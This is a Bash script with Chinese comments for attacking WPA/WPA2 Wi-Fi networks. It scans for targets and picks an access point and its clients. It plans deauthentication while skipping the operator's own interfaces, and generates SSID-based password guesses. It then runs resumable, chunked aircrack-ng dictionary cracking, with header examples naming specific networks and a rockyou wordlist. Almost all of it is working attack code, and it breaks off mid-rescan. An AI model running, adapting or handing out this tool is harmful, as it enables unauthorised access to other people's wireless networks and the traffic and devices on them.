#!/bin/bash

# git clone https://github.com/Slofi/aircrack-ng-arm64
# cd aircrack-ng-arm64
# chmod +x build.sh
# ./build.sh
# chmod +x auto_handshake.sh
# auto_handshake.sh - 扫描网络，用户选择SSID，捕获 WPA/WPA2 握手
# 用法:
#   sudo ./auto_handshake.sh [监听接口] [扫描时长(秒)]
#   sudo ./auto_handshake.sh [监听接口] [SSID] [短扫描时长(秒)]
# 示例:
#   sudo ./auto_handshake.sh wlan1              # 交互模式，扫描30秒
#   sudo ./auto_handshake.sh wlan1 60           # 交互模式，扫描60秒
#   sudo ./auto_handshake.sh wlan1 CMCC-gyHQ      # SSID直连，短扫描15秒
#   sudo ./auto_handshake.sh wlan1 CMCC-gyHQ 30   # SSID直连，短扫描30秒
#   下次继续/恢复：
#    sudo ./auto_handshake.sh wlan1 'HUAWEI-CA191J'
#   离线破解示例（需将字典放到 wps_pp/mykey/）：
#   aircrack-ng -w wps_pp/mykey/rockyou.txt wps_pp/sessions/82_D5_B4_C8_6C_45_HUAWEI-CA191J/capture_82_D5_B4_C8_6C_45_20270101_015023-01.cap



set -euo pipefail

MON_IFACE="${1:-wlan1}"
WORK_DIR="wps_pp"
MYKEY_DIR="${WORK_DIR}/mykey"
SESSIONS_DIR="${WORK_DIR}/sessions"
RUN_DIR="$(pwd)"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
DEAUTH_COUNT=5
MAX_RETRIES=5
RESCAN_TIME=20
CRACK_CHUNK_LINES="${CRACK_CHUNK_LINES:-100000}"

TARGET_SSID=""
SCAN_TIME=""
INTERRUPTED=0
trap 'INTERRUPTED=1' INT TERM

# 参数解析：$2 为纯数字 → 扫描时长；否则为 SSID
if [[ $# -lt 2 ]]; then
    SCAN_TIME=30
elif [[ "${2:-}" =~ ^[0-9]+$ ]]; then
    SCAN_TIME="$2"
else
    TARGET_SSID="$2"
    SCAN_TIME="${3:-15}"
fi

if [[ $EUID -ne 0 ]]; then
    echo "[!] 请使用 sudo 运行此脚本。"
    exit 1
fi

mkdir -p "$WORK_DIR" "$MYKEY_DIR" "$SESSIONS_DIR"

# ============================================================
# 启动清理：删除未选择保存的会话和旧版顶层临时文件
# ============================================================
cleanup_unsaved() {
    local d
    for d in "$SESSIONS_DIR"/*; do
        [[ -d "$d" ]] || continue
        if [[ ! -f "$d/.keep" ]]; then
            echo "[清理] 删除未保存的会话: $(basename "$d")"
            rm -rf "$d"
        fi
    done

    # 兼容清理旧版本直接写在 wps_pp 顶层的临时文件
    rm -f \
        "$WORK_DIR"/scan_*.csv "$WORK_DIR"/scan_*.cap "$WORK_DIR"/scan_*.kismet.* \
        "$WORK_DIR"/rescan_*.csv "$WORK_DIR"/rescan_*.cap "$WORK_DIR"/rescan_*.kismet.* \
        "$WORK_DIR"/capture_*.cap "$WORK_DIR"/capture_*.csv "$WORK_DIR"/capture_*.kismet.* \
        "$WORK_DIR"/ap_list_*.csv "$WORK_DIR"/run_*.log "$WORK_DIR"/crack_stage_*.log \
        2>/dev/null || true
    rm -rf "$WORK_DIR/gen_dict" 2>/dev/null || true
}

cleanup_unsaved

# ============================================================
# 记录本机非监听接口 MAC，避免 Deauth 自己导致 SSH 断开
# ============================================================
OWN_MACS=""
for iface in $(iw dev 2>/dev/null | awk '$1=="Interface"{print $2}'); do
    if [[ "$iface" != "$MON_IFACE" ]]; then
        mac=$(cat "/sys/class/net/$iface/address" 2>/dev/null || true)
        if [[ -n "$mac" ]]; then
            OWN_MACS+="${mac^^} "
        fi
    fi
done
echo "[*] 本机非监听接口 MAC（Deauth 时将跳过）: ${OWN_MACS:-无}"

# ============================================================
# SSID 定向密码生成
# ============================================================
generate_ssid_candidates() {
    local ssid="$1"
    local out="$2"
    local core
    core=$(printf '%s' "$ssid" | tr -cd 'a-zA-Z0-9')

    local nums=(123 1234 12345 123456 1234567 12345678 888 8888 88888 888888 \
                666 6666 66666 000 0000 00000 111 1111 11111 \
                520 520520 1314 1314520 5201314 \
                2018 2019 2020 2021 2022 2023 2024 2025 2026 \
                10086 10010 123456789 00000000 11111111 88888888 66666666 \
                654321 987654 123123 666888 888666 168 168168 518 518518 886 886886 \
                7758258 1943 9944)
    local syms=('!' '@' '#' '.' '_' '-')

    local first_char="${ssid:0:1}"
    local rest="${ssid:1}"
    local cap_first="${first_char^^}${rest}"

    {
        printf '%s\n' "$ssid"
        printf '%s\n' "${ssid,,}"
        printf '%s\n' "${ssid^^}"
        printf '%s\n' "$cap_first"

        if [[ -n "$core" && "$core" != "$ssid" ]]; then
            printf '%s\n' "$core"
            printf '%s\n' "${core,,}"
            printf '%s\n' "${core^^}"
        fi

        local -a parts=()
        IFS='+-_. @!' read -ra parts <<< "$ssid" || true
        for p in "${parts[@]}"; do
            [[ -z "$p" ]] && continue
            printf '%s\n' "$p"
            printf '%s\n' "${p,,}"
            printf '%s\n' "${p^^}"
            for n in 123 888 666 520 1314 1234 8888 6666 0000 123456; do
                printf '%s%s\n' "$p" "$n"
            done
        done

        for n in "${nums[@]}"; do
            printf '%s%s\n' "$ssid" "$n"
        done

        if [[ -n "$core" ]]; then
            for n in "${nums[@]}"; do
                printf '%s%s\n' "$core" "$n"
                printf '%s%s\n' "${core,,}" "$n"
            done
        fi

        for n in 123 888 666 520 1314 1234 8888 6666 0000; do
            printf '%s%s\n' "$n" "$ssid"
        done

        for s in "${syms[@]}"; do
            printf '%s%s\n' "$ssid" "$s"
        done

        for p in wifi home router; do
            for n in 123 888 666 1234 8888 6666; do
                printf '%s%s%s\n' "$p" "$core" "$n"
            done
            printf '%s%s\n' "$p" "$core"
        done

        local leet
        leet=$(printf '%s' "$core" | tr 'aAeEiIoOsS' '4433005511')
        if [[ -n "$leet" && "$leet" != "$core" ]]; then
            printf '%s\n' "$leet"
            for n in 123 888 666 1234 8888; do
                printf '%s%s\n' "$leet" "$n"
            done
        fi

        if [[ -n "$core" ]]; then
            printf '%s%s\n' "$core" "$core"
            printf '%s%s\n' "$core" "123"
        fi
    } | awk 'length($0) >= 8 && length($0) <= 63 && $0 !~ /[[:space:]]/' | sort -u > "$out"
}

# ============================================================
# 停止 airodump-ng，等待 CSV 刷新
# ============================================================
stop_airodump_clean() {
    local pid="$1"
    if kill -0 "$pid" 2>/dev/null; then
        kill -INT "$pid" 2>/dev/null || true
        sleep 2
        if kill -0 "$pid" 2>/dev/null; then
            kill "$pid" 2>/dev/null || true
        fi
        wait "$pid" 2>/dev/null || true
    fi
}

# ============================================================
# 判断捕获文件里是否有指定 BSSID 的握手
# ============================================================
has_handshake() {
    local bssid="$1"
    local cap="$2"
    [[ -f "$cap" ]] || return 1
    local out
    out=$(aircrack-ng "$cap" 2>/dev/null || true)
    printf '%s\n' "$out" | grep -i "$bssid" | grep -qi "handshake"
}

# ============================================================
# 解析 airodump-ng CSV
# ============================================================
parse_scan_csv() {
    local csv="$1"

    AP_INDEX=0
    STATION_TOTAL=0
    STATION_WITH_BSSID=0
    STATION_NOT_ASSOC=0

    unset AP_CLIENT_COUNT AP_PROBE_COUNT AP_CLIENT_LIST 2>/dev/null || true
    declare -gA AP_CLIENT_COUNT=()
    declare -gA AP_PROBE_COUNT=()
    declare -gA AP_CLIENT_LIST=()
    AP_BSSIDS=()
    AP_CHANNELS=()
    AP_SSIDS=()
    AP_POWERS=()

    local mode="AP"
    local f1 f2 f3 f4 f5 f6 f7 f8 f9 f10 f11 f12 f13 f14 rest
    local f1_trim bssid channel privacy power essid ap_bssid probed station_mac

    while IFS=, read -r f1 f2 f3 f4 f5 f6 f7 f8 f9 f10 f11 f12 f13 f14 rest; do
        # 只去引号和首尾空格，保留 "Station MAC" 中间空格
        f1_trim=$(printf '%s' "$f1" | tr -d '"' | sed 's/^[[:space:]]*//; s/[[:space:]]*$//')

        if [[ "$mode" == "AP" ]]; then
            [[ "$f1_trim" == "BSSID" ]] && continue

            if [[ "$f1_trim" == "Station MAC" ]]; then
                mode="STATION"
                continue
            fi

            [[ -z "$f1_trim" ]] && continue

            bssid=$(printf '%s' "$f1_trim" | tr 'a-f' 'A-F')
            channel=$(printf '%s' "$f4" | tr -d ' ')
            privacy=$(printf '%s' "$f6" | tr -d ' "')
            power=$(printf '%s' "$f9" | tr -d ' ')
            essid=$(printf '%s' "$f14" | tr -d ' "')

            [[ "$privacy" != *"WPA"* ]] && continue
            [[ -z "$essid" || "$essid" == "<length"* ]] && continue

            AP_INDEX=$((AP_INDEX + 1))
            AP_BSSIDS[$AP_INDEX]="$bssid"
            AP_CHANNELS[$AP_INDEX]="$channel"
            AP_SSIDS[$AP_INDEX]="$essid"
            AP_POWERS[$AP_INDEX]="$power"
        else
            [[ -z "$f1_trim" ]] && continue
            [[ "$f1_trim" == "Station MAC" ]] && continue

            STATION_TOTAL=$((STATION_TOTAL + 1))

            station_mac=$(printf '%s' "$f1_trim" | tr 'a-f' 'A-F')
            ap_bssid=$(printf '%s' "$f6" | tr -d ' "' | tr 'a-f' 'A-F')
            probed="$f7,$rest"

            if [[ -n "$ap_bssid" && "$ap_bssid" != "(not"* ]]; then
                STATION_WITH_BSSID=$((STATION_WITH_BSSID + 1))
                AP_CLIENT_COUNT[$ap_bssid]=$(( ${AP_CLIENT_COUNT[$ap_bssid]:-0} + 1 ))

                if [[ -n "$station_mac" && "$station_mac" =~ ^[0-9A-F]{2}: ]]; then
                    if [[ " ${AP_CLIENT_LIST[$ap_bssid]:-} " != *" $station_mac "* ]]; then
                        AP_CLIENT_LIST[$ap_bssid]="${AP_CLIENT_LIST[$ap_bssid]:-} $station_mac"
                    fi
                fi
            else
                STATION_NOT_ASSOC=$((STATION_NOT_ASSOC + 1))
                for i in $(seq 1 $AP_INDEX); do
                    if [[ -n "${AP_SSIDS[$i]:-}" && "$probed" == *"${AP_SSIDS[$i]}"* ]]; then
                        AP_PROBE_COUNT[${AP_BSSIDS[$i]}]=$(( ${AP_PROBE_COUNT[${AP_BSSIDS[$i]}]:-0} + 1 ))
                    fi
                done
            fi
        fi
    done < <(tr -d '\r' < "$csv")
}

# ============================================================
# 保存会话 meta
# ============================================================
save_meta() {
    local sdir="$1"
    cat > "${sdir}/meta.env" <<EOF
BEST_SSID=$(printf '%q' "${BEST_SSID:-}")
BEST_BSSID=$(printf '%q' "${BEST_BSSID:-}")
BEST_CHANNEL=$(printf '%q' "${BEST_CHANNEL:-}")
CAP_FILE=$(printf '%q' "${CAP_FILE:-}")
EOF
}

# ============================================================
# 保存破解进度
# ============================================================
save_progress() {
    local sdir="$1"
    local dpath="$2"
    local offset="$3"
    local done_flag="$4"
    local pf="${sdir}/crack_progress.state"

    {
        printf 'STATE_DICT_PATH=%q\n' "$dpath"
        printf 'STATE_OFFSET=%d\n' "$offset"
        printf 'STATE_DONE=%d\n' "$done_flag"
    } > "${pf}.tmp"
    mv "${pf}.tmp" "$pf"
}

# ============================================================
# 智能分层破解，支持断点续解
# ============================================================
wpa_crack_smart() {
    local cap="$1"
    local essid="$2"
    local bssid="$3"
    local mykey_dir="$4"
    local session_dir="$5"

    cd "$RUN_DIR" || return 1

    if [[ -s "${session_dir}/cracked_password.txt" ]]; then
        local oldpw
        oldpw=$(cat "${session_dir}/cracked_password.txt")
        echo "[+] 该会话已破解，密码: $oldpw"
        return 0
    fi

    local gen_dir="${session_dir}/gen_dict"
    mkdir -p "$gen_dir"

    local ssid_dict="${gen_dir}/ssid_targeted.txt"
    echo "[*] 生成基于 SSID 的定向候选密码..."
    generate_ssid_candidates "$essid" "$ssid_dict"
    local ssid_count
    ssid_count=$(wc -l < "$ssid_dict" 2>/dev/null || echo 0)
    echo "[+] 生成 $ssid_count 个定向候选: $ssid_dict"

    local -a stage_names=()
    local -a stage_dicts=()
    stage_names+=("SSID定向")
    stage_dicts+=("$ssid_dict")

    if [[ -d "$mykey_dir" ]]; then
        while IFS=$'\t' read -r lines path; do
            [[ -z "$path" ]] && continue
            stage_names+=("$(basename "$path")")
            stage_dicts+=("$path")
        done < <(
            for f in "$mykey_dir"/*.txt "$mykey_dir"/*.lst "$mykey_dir"/*.dic; do
                [[ -f "$f" ]] || continue
                lines=$(wc -l < "$f" 2>/dev/null || echo 0)
                printf '%s\t%s\n' "$lines" "$f"
            done | sort -n
        )
    fi

    local total=${#stage_names[@]}
    echo ""
    echo "[*] 破解阶段规划 ($total 个阶段，每块最多 ${CRACK_CHUNK_LINES} 行):"
    local idx
    for idx in $(seq 0 $((total - 1))); do
        local d="${stage_dicts[$idx]}"
        local n
        n=$(wc -l < "$d" 2>/dev/null || echo 0)
        printf "    阶段 %d: %-35s (%s 条)\n" "$((idx + 1))" "${stage_names[$idx]}" "$n"
    done

    # 读取进度
    local progress_file="${session_dir}/crack_progress.state"
    STATE_DICT_PATH=""
    STATE_OFFSET=0
    STATE_DONE=0
    if [[ -f "$progress_file" ]]; then
        source "$progress_file"
        echo ""
        echo "[*] 读取到破解进度: DONE=${STATE_DONE} OFFSET=${STATE_OFFSET} DICT=${STATE_DICT_PATH:-<无>}"
    fi

    if [[ "${STATE_DONE:-0}" -eq 1 ]]; then
        echo "[*] 该会话所有字典阶段之前已完成，未找到密码。"
        return 1
    fi

    local start_idx=0
    local first_offset=0
    local resuming=0
    if [[ -n "${STATE_DICT_PATH:-}" ]]; then
        for idx in $(seq 0 $((total - 1))); do
            if [[ "${stage_dicts[$idx]}" == "$STATE_DICT_PATH" ]]; then
                start_idx=$idx
                first_offset=$STATE_OFFSET
                resuming=1
                break
            fi
        done
        if [[ $resuming -eq 0 ]]; then
            echo "[!] 上次进度字典 '$STATE_DICT_PATH' 不在当前阶段列表，从头开始。"
        fi
    fi

    local chunk_file="${session_dir}/_chunk.txt"
    local out_file="${session_dir}/crack_last.log"
    local idx
    for idx in $(seq "$start_idx" $((total - 1))); do
        local name="${stage_names[$idx]}"
        local dict="${stage_dicts[$idx]}"
        local total_lines
        total_lines=$(wc -l < "$dict" 2>/dev/null || echo 0)

        if [[ "$total_lines" -eq 0 ]]; then
            echo "[*] 阶段 $((idx + 1))/$total: $name 为空，跳过"
            continue
        fi

        local offset=0
        if [[ $idx -eq $start_idx && $resuming -eq 1 ]]; then
            offset=$first_offset
        fi

        echo ""
        echo "========================================="
        echo "[阶段 $((idx + 1))/$total] $name (总 $total_lines 行，从第 $((offset + 1)) 行继续)"
        echo "========================================="

        while [[ $offset -lt $total_lines ]]; do
            if [[ $INTERRUPTED -eq 1 ]]; then
                echo ""
                echo "[!] 已中断，进度保留在当前块开头: $dict offset=$offset"
                rm -f "$chunk_file"
                exit 130
            fi

            local take=$CRACK_CHUNK_LINES
            local remain=$((total_lines - offset))
            if [[ $take -gt $remain ]]; then
                take=$remain
            fi

            # 切片
            tail -n +$((offset + 1)) "$dict" | head -n "$take" > "$chunk_file"

            # 运行前保存“块起点”
            save_progress "$session_dir" "$dict" "$offset" 0

            echo ""
            echo "[*] $name: 尝试行 $((offset + 1)) ~ $((offset + take)) / $total_lines"
            echo "[*] 执行: aircrack-ng -w <chunk> -b $bssid $cap"

            set +e
            aircrack-ng -w "$chunk_file" -b "$bssid" "$cap" 2>&1 | tee "$out_file"
            ac_rc=${PIPESTATUS[0]}
            set -e

            if [[ $INTERRUPTED -eq 1 || $ac_rc -eq 130 || $ac_rc -eq 143 ]]; then
                echo ""
                echo "[!] 已中断。未完成当前块，重启后会从本块开头继续:"
                echo "    $dict offset=$offset"
                rm -f "$chunk_file"
                exit 130
            fi

            if grep -q "KEY FOUND!" "$out_file"; then
                local key
                key=$(grep -m1 "KEY FOUND!" "$out_file" | sed -E 's/.*KEY FOUND! \[ (.*) \].*/\1/')
                echo ""
                echo "  ========================================"
                echo "  [+] 密码找到: $key"
                echo "  ========================================"
                printf '%s\n' "$key" > "${session_dir}/cracked_password.txt"
                save_progress "$session_dir" "" 0 1
                rm -f "$chunk_file"
                echo "[*] 密码已保存到: ${session_dir}/cracked_password.txt"
                return 0
            fi

            offset=$((offset + take))
            save_progress "$session_dir" "$dict" "$offset" 0
            rm -f "$chunk_file"

            echo "[*] 本块未命中，已保存进度: $dict offset=$offset"
        done

        # 当前阶段完成
        if [[ $idx -lt $((total - 1)) ]]; then
            local next_dict="${stage_dicts[$((idx + 1))]}"
            save_progress "$session_dir" "$next_dict" 0 0
        else
            save_progress "$session_dir" "" 0 1
        fi
    done

    echo ""
    echo "========================================="
    echo "[!] 所有 $total 个阶段均未找到密码。"
    echo "========================================="
    return 1
}

# ============================================================
# 检查监听模式
# ============================================================
if ! iw dev "$MON_IFACE" info 2>/dev/null | grep -q "type monitor"; then
    echo "[!] $MON_IFACE 不在 monitor 模式。请先切换："
    echo "    sudo ip link set $MON_IFACE down"
    echo "    sudo iw dev $MON_IFACE set type monitor"
    echo "    sudo ip link set $MON_IFACE up"
    exit 1
fi

echo "[*] 使用接口: $MON_IFACE"

# ============================================================
# 已保存会话列表
# ============================================================
SAVED_DIRS=()
for d in "$SESSIONS_DIR"/*; do
    [[ -d "$d" && -f "$d/.keep" ]] || continue
    SAVED_DIRS+=("$d")
done

RESUME_DIR=""

# 如果命令行指定了 SSID，优先尝试匹配已保存会话
if [[ -n "$TARGET_SSID" && ${#SAVED_DIRS[@]} -gt 0 ]]; then
    MATCH_DIR=""
    for d in "${SAVED_DIRS[@]}"; do
        [[ -f "$d/meta.env" ]] || continue
        m_essid=$(source "$d/meta.env" 2>/dev/null; printf '%s' "${BEST_SSID:-}")
        if [[ "$m_essid" == "$TARGET_SSID" || "$m_essid" == *"$TARGET_SSID"* ]]; then
            MATCH_DIR="$d"
            break
        fi
    done
    if [[ -n "$MATCH_DIR" ]]; then
        echo ""
        echo "[*] 发现已保存会话匹配 SSID '$TARGET_SSID': $MATCH_DIR"
        read -rp "是否恢复该会话并继续？[Y/n]: " ans < /dev/tty || ans="y"
        if [[ "$ans" != "n" && "$ans" != "N" ]]; then
            RESUME_DIR="$MATCH_DIR"
        fi
    fi
fi

# 未指定 SSID 时，显示已保存会话菜单
if [[ -z "$TARGET_SSID" && -z "$RESUME_DIR" && ${#SAVED_DIRS[@]} -gt 0 ]]; then
    while true; do
        echo ""
        echo "========== 已保存的 SSID 会话 =========="
        local_i=1
        for d in "${SAVED_DIRS[@]}"; do
            [[ -d "$d" ]] || continue
            m_essid="?"; m_bssid="?"; m_cap=""
            if [[ -f "$d/meta.env" ]]; then
                m_essid=$(source "$d/meta.env" 2>/dev/null; printf '%s' "${BEST_SSID:-?}")
                m_bssid=$(source "$d/meta.env" 2>/dev/null; printf '%s' "${BEST_BSSID:-?}")
                m_cap=$(source "$d/meta.env" 2>/dev/null; printf '%s' "${CAP_FILE:-}")
            fi
            pw_status="未破解"
            [[ -s "$d/cracked_password.txt" ]] && pw_status="已找到密码"
            hs_status="无握手"
            if [[ -n "$m_cap" && -f "$d/$m_cap" ]] && has_handshake "$m_bssid" "$d/$m_cap"; then
                hs_status="已有握手"
            elif [[ -n "$m_cap" && -f "$m_cap" ]] && has_handshake "$m_bssid" "$m_cap"; then
                hs_status="已有握手"
            else
                for capf in "$d"/capture*.cap; do
                    [[ -f "$capf" ]] || continue
                    if has_handshake "$m_bssid" "$capf"; then
                        hs_status="已有握手"
                        break
                    fi
                done
            fi
            printf "  %d) %s  [%s]  %s / %s\n" "$local_i" "$m_essid" "$m_bssid" "$hs_status" "$pw_status"
            local_i=$((local_i + 1))
        done
        echo "  n) 新扫描"
        echo "  d<序号>) 删除已保存会话（例: d1）"
        echo "  q) 退出"
        read -rp "请选择: " sel < /dev/tty || exit 1
        case "$sel" in
            q|Q)
                exit 0
                ;;
            n|N)
                RESUME_DIR=""
                break
                ;;
            d*)
                dn="${sel#d}"
                if [[ "$dn" =~ ^[0-9]+$ && "$dn" -ge 1 && "$dn" -le ${#SAVED_DIRS[@]} ]]; then
                    del_dir="${SAVED_DIRS[$((dn - 1))]}"
                    echo "[*] 删除已保存会话: $del_dir"
                    rm -rf "$del_dir"
                    SAVED_DIRS=()
                    for d in "$SESSIONS_DIR"/*; do
                        [[ -d "$d" && -f "$d/.keep" ]] && SAVED_DIRS+=("$d")
                    done
                    if [[ ${#SAVED_DIRS[@]} -eq 0 ]]; then
                        RESUME_DIR=""
                        break
                    fi
                    continue
                else
                    echo "[!] 无效删除序号"
                    continue
                fi
                ;;
            *)
                if [[ "$sel" =~ ^[0-9]+$ && "$sel" -ge 1 && "$sel" -le ${#SAVED_DIRS[@]} ]]; then
                    RESUME_DIR="${SAVED_DIRS[$((sel - 1))]}"
                    break
                else
                    echo "[!] 无效选择"
                    continue
                fi
                ;;
        esac
    done
fi

SESSION_DIR=""
CAPTURED=0
CAP_FILE=""
BEST_SSID=""
BEST_BSSID=""
BEST_CHANNEL=""
BEST_PWR=""
CLIENTS=0
PROBES=0
TARGET_CLIENT_LIST=""
AP_INDEX=0

# ============================================================
# 恢复会话
# ============================================================
if [[ -n "$RESUME_DIR" ]]; then
    SESSION_DIR="$RESUME_DIR"
    echo ""
    echo "[*] 恢复会话: $SESSION_DIR"
    if [[ -f "$SESSION_DIR/meta.env" ]]; then
        source "$SESSION_DIR/meta.env"
    fi

    # 建立会话日志
    exec > >(tee -a "$SESSION_DIR/run.log") 2>&1

    echo "=========================================="
    echo "  恢复已保存会话"
    echo "  时间: $(date)"
    echo "  ESSID: ${BEST_SSID:-?}"
    echo "  BSSID: ${BEST_BSSID:-?}"
    echo "  信道: ${BEST_CHANNEL:-?}"
    echo "  会话目录: $SESSION_DIR"
    echo "=========================================="

    # 已破解直接退出
    if [[ -s "$SESSION_DIR/cracked_password.txt" ]]; then
        echo "[+] 该会话已破解，密码: $(cat "$SESSION_DIR/cracked_password.txt")"
        echo "[*] 会话目录: $SESSION_DIR"
        exit 0
    fi

    # 查找已有有效握手
    for capf in "$SESSION_DIR"/capture*.cap "$SESSION_DIR"/handshake*.cap; do
        [[ -f "$capf" ]] || continue
        if has_handshake "$BEST_BSSID" "$capf"; then
            CAP_FILE="$capf"
            CAPTURED=1
            echo "[+] 会话中已有有效握手: $CAP_FILE"
            break
        fi
    done

    if [[ -n "${CAP_FILE:-}" && -f "$CAP_FILE" ]] && has_handshake "$BEST_BSSID" "$CAP_FILE"; then
        CAPTURED=1
    else
        CAPTURED=0
        CAP_FILE=""
    fi
    CLIENTS=0
    PROBES=0
    TARGET_CLIENT_LIST=""

# ============================================================
# 新扫描并创建会话
# ============================================================
else
    # ---------- 初次扫描 ----------
    echo ""
    echo "[*] 扫描附近网络 (${SCAN_TIME}s，仅 2.4GHz)..."
    SCAN_BASE="${SESSIONS_DIR}/_scan_${TIMESTAMP}"
    airodump-ng --band bg --output-format csv --write-interval 1 -u 1 -w "$SCAN_BASE" "$MON_IFACE" >/dev/null 2>&1 &
    SCAN_PID=$!
    sleep "$SCAN_TIME"
    stop_airodump_clean "$SCAN_PID"

    CSV_FILE="${SCAN_BASE}-01.csv"
    if [[ ! -f "$CSV_FILE" ]]; then
        echo "[!] 扫描未生成 CSV 文件。"
        exit 1
    fi

    parse_scan_csv "$CSV_FILE"

    echo ""
    echo "[*] 附近的 WPA/WPA2 网络："
    echo "------------------------------------------------------------"
    printf "%-4s %-18s %-5s %-5s %-8s %-6s %s\n" "序号" "BSSID" "信道" "信号" "已关联" "Probe" "ESSID"
    echo "------------------------------------------------------------"

    if [[ $AP_INDEX -gt 0 ]]; then
        for i in $(seq 1 $AP_INDEX); do
            bssid="${AP_BSSIDS[$i]}"
            clients="${AP_CLIENT_COUNT[$bssid]:-0}"
            probes="${AP_PROBE_COUNT[$bssid]:-0}"
            printf "%-4d %-18s %-5s %-5s %-8d %-6d %s\n" \
                "$i" "$bssid" "${AP_CHANNELS[$i]}" "${AP_POWERS[$i]}" "$clients" "$probes" "${AP_SSIDS[$i]}"
        done
    fi
    echo "------------------------------------------------------------"

    if [[ $AP_INDEX -eq 0 ]]; then
        echo "[!] 未找到可用的 WPA/WPA2 网络。"
        exit 1
    fi

    echo ""
    echo "[诊断] Station 记录=$STATION_TOTAL，已关联=$STATION_WITH_BSSID，未关联/探测=$STATION_NOT_ASSOC"

    # ---------- 选择目标 ----------
    SELECTED_INDEX=""

    if [[ -n "$TARGET_SSID" ]]; then
        echo "[*] SSID 直连模式：查找 '$TARGET_SSID'..."

        pick_best() {
            local pattern="$1"
            local mode="$2"
            local best_idx=""
            local best_clients=-1
            local best_pwr=-999
            for i in $(seq 1 $AP_INDEX); do
                local match=0
                if [[ "$mode" == "exact" && "${AP_SSIDS[$i]}" == "$pattern" ]]; then
                    match=1
                elif [[ "$mode" == "partial" && "${AP_SSIDS[$i]}" == *"$pattern"* ]]; then
                    match=1
                fi
                [[ $match -eq 0 ]] && continue

                local bssid="${AP_BSSIDS[$i]}"
                local clients=$(( ${AP_CLIENT_COUNT[$bssid]:-0} + ${AP_PROBE_COUNT[$bssid]:-0} ))
                local pwr="${AP_POWERS[$i]}"
                if [[ "$pwr" =~ ^-[0-9]+$ ]]; then
                    if [[ $clients -gt $best_clients ]] || { [[ $clients -eq $best_clients ]] && [[ "$pwr" -gt "$best_pwr" ]]; }; then
                        best_clients=$clients
                        best_pwr=$pwr
                        best_idx=$i
                    fi
                fi
            done
            printf '%s' "$best_idx"
        }

        SELECTED_INDEX=$(pick_best "$TARGET_SSID" exact)
        [[ -z "$SELECTED_INDEX" ]] && SELECTED_INDEX=$(pick_best "$TARGET_SSID" partial)

        if [[ -z "$SELECTED_INDEX" ]]; then
            echo "[!] 未找到 SSID '$TARGET_SSID'。"
            echo "    可延长扫描重试: sudo $0 $MON_IFACE '$TARGET_SSID' 30"
            rm -f "$CSV_FILE"
            exit 1
        fi
    else
        while true; do
            read -rp "请输入目标序号或 ESSID: " choice < /dev/tty || exit 1
            [[ -z "$choice" ]] && continue

            if [[ "$choice" =~ ^[0-9]+$ ]] && [[ "$choice" -ge 1 && "$choice" -le $AP_INDEX ]]; then
                SELECTED_INDEX=$choice
            fi

            if [[ -z "$SELECTED_INDEX" ]]; then
                for i in $(seq 1 $AP_INDEX); do
                    if [[ "${AP_SSIDS[$i]}" == "$choice" ]]; then
                        SELECTED_INDEX=$i
                        break
                    fi
                done
                if [[ -z "$SELECTED_INDEX" ]]; then
                    for i in $(seq 1 $AP_INDEX); do
                        if [[ "${AP_SSIDS[$i]}" == *"$choice"* ]]; then
                            SELECTED_INDEX=$i
                            break
                        fi
                    done
                fi
            fi

            if [[ -n "$SELECTED_INDEX" ]]; then
                break
            else
                echo "[!] 无效选择，请重试。"
            fi
        done
    fi

    BEST_BSSID="${AP_BSSIDS[$SELECTED_INDEX]}"
    BEST_CHANNEL="${AP_CHANNELS[$SELECTED_INDEX]}"
    BEST_SSID="${AP_SSIDS[$SELECTED_INDEX]}"
    BEST_PWR="${AP_POWERS[$SELECTED_INDEX]}"
    CLIENTS="${AP_CLIENT_COUNT[$BEST_BSSID]:-0}"
    PROBES="${AP_PROBE_COUNT[$BEST_BSSID]:-0}"
    TARGET_CLIENT_LIST="${AP_CLIENT_LIST[$BEST_BSSID]:-}"

    # ---------- 创建会话目录 ----------
    SSID_SAFE=$(printf '%s' "$BEST_SSID" | sed 's/[^a-zA-Z0-9._-]/_/g')
    BSSID_SAFE="${BEST_BSSID//:/_}"
    BASE_DIR="${SESSIONS_DIR}/${BSSID_SAFE}_${SSID_SAFE}"
    if [[ -e "$BASE_DIR" ]]; then
        SESSION_DIR="${BASE_DIR}_${TIMESTAMP}"
    else
        SESSION_DIR="$BASE_DIR"
    fi
    mkdir -p "$SESSION_DIR"

    cp "$CSV_FILE" "${SESSION_DIR}/ap_list_${TIMESTAMP}.csv" 2>/dev/null || true
    rm -f "$CSV_FILE"

    # 询问是否保存会话
    echo ""
    read -rp "是否为 SSID '$BEST_SSID' 保存处理信息并支持断点续解？[y/N]: " ans < /dev/tty || ans=""
    if [[ "$ans" == "y" || "$ans" == "Y" ]]; then
        touch "$SESSION_DIR/.keep"
        echo "[+] 已标记保存会话: $SESSION_DIR"
    else
        echo "[*] 未保存。下次运行脚本启动时会自动清理本会话目录和日志。"
    fi

    save_meta "$SESSION_DIR"

    # 建立会话日志
    exec > >(tee -a "$SESSION_DIR/run.log") 2>&1

    echo "=========================================="
    echo "  新会话"
    echo "  时间: $(date)"
    echo "  ESSID: $BEST_SSID"
    echo "  BSSID: $BEST_BSSID"
    echo "  信道: $BEST_CHANNEL"
    echo "  信号: $BEST_PWR"
    echo "  已关联客户端: $CLIENTS"
    echo "  Probe: $PROBES"
    echo "  会话目录: $SESSION_DIR"
    echo "=========================================="
    echo "[+] 已选择: ESSID='$BEST_SSID' BSSID=$BEST_BSSID 信道=$BEST_CHANNEL 信号=$BEST_PWR 已关联=$CLIENTS Probe=$PROBES"
fi

# ============================================================
# 如果没有有效握手，执行定向扫描 + 抓包
# ============================================================
if [[ $CAPTURED -eq 0 ]]; then
    echo ""
    echo "[*] 锁定信道 $BEST_CHANNEL 定向扫描 ${RESCAN_TIME}s（不跳频，稳定获取客户端）..."
    RE_BASE="${SESSION_DIR}/rescan_${TIMESTAMP}"
    airodump-ng --bssid "$BEST_BSSID" -c "$BEST_CHANNEL" --output-format csv --write-interval 1 -u 1 -w "$RE_BASE" "$MON_IFACE" >/dev/null 2>&1 &
    RE_PID=$!
    sleep "$RESCAN_TIME"
    stop_airodump_clean "$RE_PID"

    RE_CSV="${RE_BASE}-01.csv"
    if [[ -f "$RE_CSV" ]]; then
        parse_scan_csv "$RE_CSV"
        NEW_CLIENTS="${AP_CLIENT_COUNT[$BEST_BSSID]:-0}"
        NEW_PROBES="${AP_PROBE_COUNT[$BEST_BSSID]:-0}"
        NEW_CLIENT_LIST="${AP_CLIENT_LIST[$BEST_BSSID]:-}"
        echo "[+] 定向扫描结果: 已关联=$NEW_CLIENTS Probe=$NEW_PROBES 客户端MAC:${NEW_CLIENT_LIST:-无}"

